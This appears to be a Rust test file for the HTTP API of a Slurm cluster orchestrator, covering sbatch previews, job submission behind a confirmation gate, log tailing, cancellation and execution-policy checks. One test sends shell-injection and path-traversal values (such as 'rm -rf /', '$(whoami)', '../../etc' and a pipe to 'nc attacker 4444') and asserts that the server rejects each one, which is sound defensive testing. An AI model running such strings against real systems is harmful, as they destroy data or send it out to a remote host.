//! HTTP contract tests for Phase A4: HPC / Slurm Cluster Orchestrator.
//!
//! Covers:
//! - Offline / non-Slurm graceful fallback (`slurm_available: false`, HTTP 200)
//! - Online Slurm queue & partition parsing
//! - Reproducible `sbatch` preview generation across all supported astrophysics toolkits
//! - Strict shell-injection & path-traversal rejection (HTTP 400)
//! - Explicit confirmation gate (`confirm: true`) and offline 503 behavior on submit
//! - Bounded safe tail reading and bad job ID rejection on `GET /api/cluster/jobs/{id}/logs`

use axum::body::Body;
use axum::http::{header, Request, StatusCode};
use cgs_server::slurm_cluster::{
    BoxFuture, SlurmBackend, SlurmBinariesStatus, SlurmClusterState, SUPPORTED_TOOLKITS,
};
use cgs_server::{build_router, AppState};
use http_body_util::BodyExt;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use tower::ServiceExt;

struct OfflineSlurmBackend;

impl SlurmBackend for OfflineSlurmBackend {
    fn probe_binaries(&self) -> SlurmBinariesStatus {
        SlurmBinariesStatus {
            squeue: false,
            sinfo: false,
            sacct: false,
            sbatch: false,
            scancel: false,
        }
    }
    fn query_squeue(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async { Err("squeue missing".to_string()) })
    }
    fn query_sinfo(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async { Err("sinfo missing".to_string()) })
    }
    fn submit_sbatch(&self, _script_path: &Path) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async { Err("sbatch missing".to_string()) })
    }
}

struct MockOnlineSlurmBackend;

impl SlurmBackend for MockOnlineSlurmBackend {
    fn probe_binaries(&self) -> SlurmBinariesStatus {
        SlurmBinariesStatus {
            squeue: true,
            sinfo: true,
            sacct: true,
            sbatch: true,
            scancel: true,
        }
    }
    fn query_squeue(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async {
            Ok("420001|halosight_yt|public|RUNNING|0:12:34|02:00:00|1|16|sc060\n\
                420002|halosight_rascas|gpu|PENDING|0:00|06:00:00|2|32|(Resources)\n"
                .to_string())
        })
    }
    fn query_sinfo(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async {
            Ok("public*|up|7-00:00:00|60|mix|128|515558|(null)\n\
                gpu|up|2-00:00:00|12|idle|48|515582|gpu:a100:4\n"
                .to_string())
        })
    }
    fn query_sacct_recent(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async {
            Ok("419900|halosight_cloudy|htc|COMPLETED|0:0|00:18:10\n\
                419901|halosight_yt|public|OUT_OF_MEMORY|0:125|00:42:00\n"
                .to_string())
        })
    }
    fn submit_sbatch(&self, script_path: &Path) -> BoxFuture<'_, Result<String, String>> {
        let exists = script_path.is_file();
        Box::pin(async move {
            if !exists {
                return Err("script file missing".to_string());
            }
            Ok("420099;sol\n".to_string())
        })
    }
    fn cancel_job(&self, job_id: &str) -> BoxFuture<'_, Result<String, String>> {
        let id = job_id.to_string();
        Box::pin(async move { Ok(format!("Cancelled job {id}")) })
    }
}

fn make_test_app(backend: Arc<dyn SlurmBackend>, tag: &str) -> (axum::Router, PathBuf) {
    let tmp = std::env::temp_dir().join(format!(
        "cgs-pa4-slurm-{tag}-{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos()
    ));
    let jobs_dir = tmp.join("slurm_jobs");
    let _ = std::fs::create_dir_all(&jobs_dir);
    let mut state = AppState::new(tmp.join("no-ui"), tmp.clone());
    state.slurm_cluster = SlurmClusterState::with_backend(jobs_dir.clone(), backend);
    (build_router(state), jobs_dir)
}

async fn send_json(
    app: &axum::Router,
    req: Request<Body>,
) -> (StatusCode, serde_json::Value) {
    let resp = app.clone().oneshot(req).await.unwrap();
    let status = resp.status();
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    let json: serde_json::Value = serde_json::from_slice(&bytes).unwrap_or_else(|e| {
        panic!(
            "Expected JSON (status={status}), got {:?}: {e}",
            String::from_utf8_lossy(&bytes)
        )
    });
    (status, json)
}

#[tokio::test]
async fn cluster_status_offline_graceful_fallback() {
    let (app, jobs_dir) = make_test_app(Arc::new(OfflineSlurmBackend), "offline");
    let req = Request::builder()
        .method("GET")
        .uri("/api/cluster/status")
        .body(Body::empty())
        .unwrap();
    let (status, json) = send_json(&app, req).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(json["slurm_available"], false);
    assert_eq!(json["binaries"]["sbatch"], false);
    assert!(json["cpu_cores"].as_u64().unwrap_or(0) >= 1);
    assert!(json["hostname"].as_str().is_some_and(|s| !s.is_empty()));
    assert_eq!(json["active_jobs"].as_array().unwrap().len(), 0);
    assert_eq!(json["partitions"].as_array().unwrap().len(), 0);
    let _ = std::fs::remove_dir_all(jobs_dir.parent().unwrap());
}

#[tokio::test]
async fn cluster_status_online_parses_queue_and_partitions() {
    let (app, jobs_dir) = make_test_app(Arc::new(MockOnlineSlurmBackend), "online");
    let req = Request::builder()
        .method("GET")
        .uri("/api/cluster/status")
        .body(Body::empty())
        .unwrap();
    let (status, json) = send_json(&app, req).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(json["slurm_available"], true);
    assert_eq!(json["binaries"]["squeue"], true);
    assert_eq!(json["active_jobs"].as_array().unwrap().len(), 2);
    assert_eq!(json["active_jobs"][0]["job_id"], "420001");
    assert_eq!(json["partitions"].as_array().unwrap().len(), 2);
    assert_eq!(json["partitions"][1]["gres"], "gpu:a100:4");
    let _ = std::fs::remove_dir_all(jobs_dir.parent().unwrap());
}

#[tokio::test]
async fn sbatch_preview_supports_all_astrophysics_toolkits() {
    let (app, jobs_dir) = make_test_app(Arc::new(OfflineSlurmBackend), "preview");
    for toolkit in SUPPORTED_TOOLKITS {
        let body = if *toolkit == "custom_python" {
            serde_json::json!({
                "toolkit": toolkit,
                "partition": "public",
                "nodes": 1,
                "cpus_per_task": 8,
                "mem_gb": 32,
                "gpus": 1,
                "gpu_type": "a100",
                "walltime": "01:30:00",
                "python_command": "scripts/run_cgm.py --snap snap_099.hdf5"
            })
        } else {
            serde_json::json!({
                "toolkit": toolkit,
                "partition": "public",
                "nodes": 1,
                "cpus_per_task": 8,
                "mem_gb": 32,
                "gpus": 0,
                "walltime": "02:00:00"
            })
        };
        let req = Request::builder()
            .method("POST")
            .uri("/api/cluster/sbatch/preview")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(body.to_string()))
            .unwrap();
        let (status, json) = send_json(&app, req).await;
        assert_eq!(status, StatusCode::OK, "toolkit={toolkit}, resp={json}");
        let script = json["script"].as_str().unwrap();
        assert!(script.starts_with("#!/usr/bin/env bash\n"));
        assert!(script.contains("#SBATCH --partition=public"));
        assert!(script.contains("#SBATCH --cpus-per-task=8"));
        assert!(script.contains("#SBATCH --mem=32G"));
        assert!(script.contains("set -euo pipefail"));
    }
    let _ = std::fs::remove_dir_all(jobs_dir.parent().unwrap());
}

#[tokio::test]
async fn sbatch_preview_rejects_shell_injection_and_traversal() {
    let (app, jobs_dir) = make_test_app(Arc::new(OfflineSlurmBackend), "inject");
    let bad_payloads = [
        serde_json::json!({ "toolkit": "yt", "partition": "public; rm -rf /" }),
        serde_json::json!({ "toolkit": "yt", "job_name": "ok\n#SBATCH --wrap=id" }),
        serde_json::json!({ "toolkit": "yt", "output_dir": "../../etc" }),
        serde_json::json!({ "toolkit": "yt", "input_path": "$(whoami).hdf5" }),
        serde_json::json!({ "toolkit": "yt", "extra_args": ["--threads=4;id"] }),
        serde_json::json!({ "toolkit": "yt", "walltime": "01:00:00 && id" }),
        serde_json::json!({
            "toolkit": "custom_python",
            "python_command": "run.py | nc attacker 4444"
        }),
        serde_json::json!({ "toolkit": "unknown_tool" }),
    ];

    for payload in bad_payloads {
        let req = Request::builder()
            .method("POST")
            .uri("/api/cluster/sbatch/preview")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(payload.to_string()))
            .unwrap();
        let (status, json) = send_json(&app, req).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "payload={payload}");
        assert!(json["error"].is_string());
    }
    let _ = std::fs::remove_dir_all(jobs_dir.parent().unwrap());
}

#[tokio::test]
async fn sbatch_submit_enforces_confirmation_gate_and_offline_503() {
    // 1. Unconfirmed -> 400
    let (offline_app, offline_dir) = make_test_app(Arc::new(OfflineSlurmBackend), "sub-off");
    let req = Request::builder()
        .method("POST")
        .uri("/api/cluster/sbatch/submit")
        .header(header::CONTENT_TYPE, "application/json")
        .body(Body::from(
            serde_json::json!({
                "toolkit": "yt",
                "confirm": false
            })
            .to_string(),
        ))
        .unwrap();
    let (status, json) = send_json(&offline_app, req).await;
    assert_eq!(status, StatusCode::BAD_REQUEST);
    assert!(json["error"]
        .as_str()
        .unwrap()
        .to_lowercase()
        .contains("confirm"));

    // 2. Confirmed on offline host -> 503
    let req = Request::builder()
        .method("POST")
        .uri("/api/cluster/sbatch/submit")
        .header(header::CONTENT_TYPE, "application/json")
        .body(Body::from(
            serde_json::json!({
                "toolkit": "yt",
                "confirm": true
            })
            .to_string(),
        ))
        .unwrap();
    let (status, json) = send_json(&offline_app, req).await;
    assert_eq!(status, StatusCode::SERVICE_UNAVAILABLE);
    assert!(json["error"].is_string());
    let _ = std::fs::remove_dir_all(offline_dir.parent().unwrap());

    // 3. Confirmed on mock online cluster -> 200 + script written + logs readable
    let (online_app, online_dir) = make_test_app(Arc::new(MockOnlineSlurmBackend), "sub-on");
    let req = Request::builder()
        .method("POST")
        .uri("/api/cluster/sbatch/submit")
        .header(header::CONTENT_TYPE, "application/json")
        .body(Body::from(
            serde_json::json!({
                "toolkit": "cloudy",
                "job_name": "cloudy_grid_test",
                "partition": "public",
                "cpus_per_task": 8,
                "mem_gb": 32,
                "walltime": "01:00:00",
                "confirm": true
            })
            .to_string(),
        ))
        .unwrap();
    let (status, json) = send_json(&online_app, req).await;
    assert_eq!(status, StatusCode::OK, "resp={json}");
    assert_eq!(json["job_id"], "420099");
    let script_path = PathBuf::from(json["script_path"].as_str().unwrap());
    let log_path = PathBuf::from(json["log_path"].as_str().unwrap());
    assert!(script_path.is_file(), "sbatch script must be written to disk");

    // Write synthetic multi-line stdout log and test bounded tail endpoint
    let lines: Vec<String> = (1..=50).map(|i| format!("line-{i:02}")).collect();
    std::fs::write(&log_path, lines.join("\n")).unwrap();

    let log_req = Request::builder()
        .method("GET")
        .uri("/api/cluster/jobs/420099/logs?tail_lines=5")
        .body(Body::empty())
        .unwrap();
    let (log_status, log_json) = send_json(&online_app, log_req).await;
    assert_eq!(log_status, StatusCode::OK, "log_json={log_json}");
    assert_eq!(log_json["job_id"], "420099");
    assert_eq!(log_json["stdout_truncated"], true);
    assert_eq!(
        log_json["stdout"].as_str().unwrap(),
        "line-46\nline-47\nline-48\nline-49\nline-50"
    );

    // Invalid job ID -> 400
    let bad_req = Request::builder()
        .method("GET")
        .uri("/api/cluster/jobs/123;rm/logs")
        .body(Body::empty())
        .unwrap();
    let (bad_status, _) = send_json(&online_app, bad_req).await;
    assert_eq!(bad_status, StatusCode::BAD_REQUEST);

    // Unknown job ID -> 404
    let miss_req = Request::builder()
        .method("GET")
        .uri("/api/cluster/jobs/9999999/logs")
        .body(Body::empty())
        .unwrap();
    let (miss_status, _) = send_json(&online_app, miss_req).await;
    assert_eq!(miss_status, StatusCode::NOT_FOUND);

    let _ = std::fs::remove_dir_all(online_dir.parent().unwrap());
}

struct FailingControllerBackend;

impl SlurmBackend for FailingControllerBackend {
    fn probe_binaries(&self) -> SlurmBinariesStatus {
        SlurmBinariesStatus {
            squeue: true,
            sinfo: true,
            sacct: true,
            sbatch: true,
            scancel: true,
        }
    }
    fn query_squeue(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async { Err("slurm_load_jobs error: Unable to contact slurm controller".to_string()) })
    }
    fn query_sinfo(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async { Err("slurm_load_partitions error: Unable to contact slurm controller".to_string()) })
    }
    fn query_sacct_recent(&self) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async { Err("sacct error: slurmdbd down".to_string()) })
    }
    fn submit_sbatch(&self, _script_path: &Path) -> BoxFuture<'_, Result<String, String>> {
        Box::pin(async { Err("sbatch: error: Batch job submission failed".to_string()) })
    }
}

#[tokio::test]
async fn cluster_cancel_sacct_history_and_outage_recovery() {
    // 1. Online cancel + sacct recent_jobs
    let (online_app, online_dir) = make_test_app(Arc::new(MockOnlineSlurmBackend), "w74e-online");
    let (st_code, st_json) = send_json(
        &online_app,
        Request::builder()
            .method("GET")
            .uri("/api/cluster/status")
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(st_code, StatusCode::OK);
    assert_eq!(st_json["slurm_available"], true);
    assert_eq!(st_json["binaries"]["scancel"], true);
    assert_eq!(st_json["partitions"][0]["is_default"], true);
    assert_eq!(st_json["recent_jobs"].as_array().unwrap().len(), 2);
    assert_eq!(st_json["recent_jobs"][0]["job_id"], "419901");

    // Mark 420001 as a workspace-tracked job via its persisted SubmittedJobRecord metadata file in jobs_dir.
    let now_ms = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis() as u64;
    let tracked_record = cgs_server::slurm_cluster::SubmittedJobRecord {
        job_id: "420001".to_string(),
        job_name: "contract_cancel_job".to_string(),
        toolkit: "yt".to_string(),
        script_path: online_dir.join("contract_cancel_job.sbatch"),
        log_path: online_dir.join("halosight-contract_cancel_job-420001.out"),
        err_path: online_dir.join("halosight-contract_cancel_job-420001.err"),
        submitted_at_ms: now_ms,
    };
    std::fs::write(
        online_dir.join("420001.meta.json"),
        serde_json::to_vec(&tracked_record).unwrap(),
    )
    .unwrap();

    let (cancel_code, cancel_json) = send_json(
        &online_app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/jobs/420001/cancel")
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(cancel_code, StatusCode::OK, "cancel_json={cancel_json}");
    assert_eq!(cancel_json["cancelled"], true);
    assert_eq!(cancel_json["job_id"], "420001");

    let (bad_cancel_code, _) = send_json(
        &online_app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/jobs/420001;id/cancel")
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(bad_cancel_code, StatusCode::BAD_REQUEST);

    // Submitting with a distinct relative working_dir creates and confines it before sbatch.
    let work_submit = serde_json::json!({
        "toolkit": "yt",
        "job_name": "workdir_check",
        "output_dir": "out_sub",
        "working_dir": "work_sub",
        "confirm": true
    });
    let (work_code, work_json) = send_json(
        &online_app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/sbatch/submit")
            .header("content-type", "application/json")
            .body(Body::from(work_submit.to_string()))
            .unwrap(),
    )
    .await;
    assert_eq!(work_code, StatusCode::OK, "work_json={work_json}");
    assert!(
        online_dir.join("work_sub").is_dir(),
        "working_dir must be created on disk before sbatch --chdir"
    );
    let _ = std::fs::remove_dir_all(online_dir.parent().unwrap());

    // 2. Offline cancel returns 503 (for a workspace-tracked job)
    let (off_app, off_dir) = make_test_app(Arc::new(OfflineSlurmBackend), "w74e-offline");
    let offline_tracked = cgs_server::slurm_cluster::SubmittedJobRecord {
        job_id: "420001".to_string(),
        job_name: "offline_cancel_job".to_string(),
        toolkit: "yt".to_string(),
        script_path: off_dir.join("offline_cancel_job.sbatch"),
        log_path: off_dir.join("halosight-offline_cancel_job-420001.out"),
        err_path: off_dir.join("halosight-offline_cancel_job-420001.err"),
        submitted_at_ms: now_ms,
    };
    std::fs::write(
        off_dir.join("420001.meta.json"),
        serde_json::to_vec(&offline_tracked).unwrap(),
    )
    .unwrap();
    let (off_cancel_code, _) = send_json(
        &off_app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/jobs/420001/cancel")
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(off_cancel_code, StatusCode::SERVICE_UNAVAILABLE);
    let _ = std::fs::remove_dir_all(off_dir.parent().unwrap());

    // 3. Controller outage -> slurm_available=false and failed submit leaves no orphan .sbatch
    let (fail_app, fail_dir) = make_test_app(Arc::new(FailingControllerBackend), "w74e-fail");
    let (outage_code, outage_json) = send_json(
        &fail_app,
        Request::builder()
            .method("GET")
            .uri("/api/cluster/status")
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(outage_code, StatusCode::OK);
    assert_eq!(outage_json["slurm_available"], false);
    assert!(!outage_json["warnings"].as_array().unwrap().is_empty());

    let submit_payload = serde_json::json!({
        "toolkit": "yt",
        "job_name": "orphan_check",
        "confirm": true
    });
    let (sub_code, _) = send_json(
        &fail_app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/sbatch/submit")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(submit_payload.to_string()))
            .unwrap(),
    )
    .await;
    assert_eq!(sub_code, StatusCode::BAD_GATEWAY);
    let remaining_scripts: Vec<_> = std::fs::read_dir(&fail_dir)
        .unwrap()
        .flatten()
        .filter(|e| e.path().extension().and_then(|s| s.to_str()) == Some("sbatch"))
        .collect();
    assert!(
        remaining_scripts.is_empty(),
        "failed submit must not leave orphaned .sbatch scripts"
    );
    let _ = std::fs::remove_dir_all(fail_dir.parent().unwrap());
}

#[tokio::test]
async fn orchestrator_slurm_node_approval_enforces_execution_policy() {
    let tmp = std::env::temp_dir().join(format!(
        "cgs-r30-orch-policy-{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos()
    ));
    let jobs_dir = tmp.join("slurm_jobs");
    std::fs::create_dir_all(&jobs_dir).unwrap();
    let mut state = AppState::new(tmp.join("no-ui"), tmp.clone());
    state.slurm_cluster =
        SlurmClusterState::with_backend(jobs_dir.clone(), Arc::new(MockOnlineSlurmBackend));
    state.notebook =
        cgs_server::jupyter_bridge::NotebookBridgeState::new().with_allow_override(false);

    let dag = state
        .agent_orchestrator
        .create_dag(cgs_server::agent_orchestrator::CreateDagRequest {
            name: Some("Slurm Policy Gate Test".to_string()),
            nodes: Some(vec![cgs_server::agent_orchestrator::DagTemplateNodeSpec {
                id: "slurm-step".to_string(),
                label: "Slurm Dispatch".to_string(),
                tool: "yt".to_string(),
                role: "HPC".to_string(),
                description: "Requires execution policy".to_string(),
                params: serde_json::json!({}),
                execution_target: cgs_server::agent_orchestrator::ExecutionTarget::Slurm,
                slurm_spec: None,
                approval_gate: None,
            }]),
            edges: Some(vec![]),
            ..Default::default()
        })
        .unwrap();
    let paused = state
        .agent_orchestrator
        .run_dag_with_slurm_dir(&dag.id, &jobs_dir)
        .unwrap();
    assert_eq!(
        paused.status,
        cgs_server::agent_orchestrator::WorkerState::WaitingApproval
    );

    let app = build_router(state);

    // Approving a Slurm node while execution_policy() is disabled must return 403 Forbidden
    let (status, json) = send_json(
        &app,
        Request::builder()
            .method("POST")
            .uri(format!(
                "/api/orchestrator/dags/{}/nodes/slurm-step/approve",
                dag.id
            ))
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(
                serde_json::json!({ "approved": true }).to_string(),
            ))
            .unwrap(),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "resp={json}");
    assert_eq!(json["code"], "EXECUTION_POLICY_DISABLED");

    // Rejecting the Slurm node must still succeed (not blocked by execution policy)
    let (rej_status, rej_json) = send_json(
        &app,
        Request::builder()
            .method("POST")
            .uri(format!(
                "/api/orchestrator/dags/{}/nodes/slurm-step/approve",
                dag.id
            ))
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(
                serde_json::json!({ "approved": false, "note": "rejected" }).to_string(),
            ))
            .unwrap(),
    )
    .await;
    assert_eq!(rej_status, StatusCode::OK, "rej_json={rej_json}");

    let _ = std::fs::remove_dir_all(&tmp);
}

#[tokio::test]
async fn slurm_mutation_semaphore_saturation_returns_429() {
    let tmp = std::env::temp_dir().join(format!(
        "cgs-r30-sem429-{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos()
    ));
    let jobs_dir = tmp.join("slurm_jobs");
    std::fs::create_dir_all(&jobs_dir).unwrap();
    let mut state = AppState::new(tmp.join("no-ui"), tmp.clone());
    state.slurm_cluster =
        SlurmClusterState::with_backend(jobs_dir.clone(), Arc::new(MockOnlineSlurmBackend));

    // Track job 420001 so cancel reaches the semaphore acquisition path
    let now_ms = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis() as u64;
    state
        .slurm_cluster
        .record_submitted_job(cgs_server::slurm_cluster::SubmittedJobRecord {
            job_id: "420001".to_string(),
            job_name: "sat_job".to_string(),
            toolkit: "yt".to_string(),
            script_path: jobs_dir.join("sat_job.sbatch"),
            log_path: jobs_dir.join("halosight-sat_job-420001.out"),
            err_path: jobs_dir.join("halosight-sat_job-420001.err"),
            submitted_at_ms: now_ms,
        });

    // Exhaust all permits on the mutation semaphore
    let sem = state.slurm_cluster.mutation_semaphore.clone();
    let avail = sem.available_permits();
    let _held = sem.acquire_many(avail as u32).await.unwrap();

    let app = build_router(state);

    let submit_fut = send_json(
        &app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/sbatch/submit")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(
                serde_json::json!({
                    "toolkit": "yt",
                    "job_name": "sem_test",
                    "confirm": true
                })
                .to_string(),
            ))
            .unwrap(),
    );
    let cancel_fut = send_json(
        &app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/jobs/420001/cancel")
            .body(Body::empty())
            .unwrap(),
    );

    let ((sub_status, sub_json), (can_status, can_json)) = tokio::join!(submit_fut, cancel_fut);
    assert_eq!(sub_status, StatusCode::TOO_MANY_REQUESTS, "sub={sub_json}");
    assert_eq!(can_status, StatusCode::TOO_MANY_REQUESTS, "can={can_json}");

    let _ = std::fs::remove_dir_all(&tmp);
}

#[tokio::test]
async fn job_logs_handler_clamps_tail_lines_and_max_bytes_and_fresh_jobs_dir_works() {
    // 1. Fresh uncreated jobs_dir works on preview & submit
    let tmp = std::env::temp_dir().join(format!(
        "cgs-r30-fresh-logs-{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos()
    ));
    std::fs::create_dir_all(&tmp).unwrap();
    let uncreated_jobs_dir = tmp.join("slurm_jobs");
    assert!(!uncreated_jobs_dir.exists());
    let mut state = AppState::new(tmp.join("no-ui"), tmp.clone());
    state.slurm_cluster = SlurmClusterState::with_backend(
        uncreated_jobs_dir.clone(),
        Arc::new(MockOnlineSlurmBackend),
    );
    let app = build_router(state);

    let (prev_status, prev_json) = send_json(
        &app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/sbatch/preview")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(
                serde_json::json!({ "toolkit": "yt", "job_name": "fresh_prev" }).to_string(),
            ))
            .unwrap(),
    )
    .await;
    assert_eq!(prev_status, StatusCode::OK, "prev={prev_json}");

    let (sub_status, sub_json) = send_json(
        &app,
        Request::builder()
            .method("POST")
            .uri("/api/cluster/sbatch/submit")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(
                serde_json::json!({
                    "toolkit": "yt",
                    "job_name": "fresh_sub",
                    "confirm": true
                })
                .to_string(),
            ))
            .unwrap(),
    )
    .await;
    assert_eq!(sub_status, StatusCode::OK, "sub={sub_json}");

    // 2. Write a 4 KiB multi-line log and verify tail_lines / max_bytes clamping
    let log_path = PathBuf::from(sub_json["log_path"].as_str().unwrap());
    let lines: Vec<String> = (1..=80)
        .map(|i| format!("line-{i:03}-{}", "x".repeat(40)))
        .collect();
    std::fs::write(&log_path, lines.join("\n")).unwrap();

    // tail_lines=0 clamps to 1, max_bytes=10 clamps to 1024
    let (st_lo, json_lo) = send_json(
        &app,
        Request::builder()
            .method("GET")
            .uri("/api/cluster/jobs/420099/logs?tail_lines=0&max_bytes=10")
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(st_lo, StatusCode::OK, "lo={json_lo}");
    assert_eq!(json_lo["tail_lines"], 1);
    assert_eq!(json_lo["stdout_truncated"], true);
    assert_eq!(json_lo["stdout"].as_str().unwrap().lines().count(), 1);

    // tail_lines=99999 clamps to MAX_TAIL_LINES (1000), max_bytes=99999999 clamps cleanly
    let (st_hi, json_hi) = send_json(
        &app,
        Request::builder()
            .method("GET")
            .uri("/api/cluster/jobs/420099/logs?tail_lines=99999&max_bytes=99999999")
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(st_hi, StatusCode::OK, "hi={json_hi}");
    assert_eq!(json_hi["tail_lines"], 1000);
    assert_eq!(json_hi["stdout"].as_str().unwrap().lines().count(), 80);

    let _ = std::fs::remove_dir_all(&tmp);
}
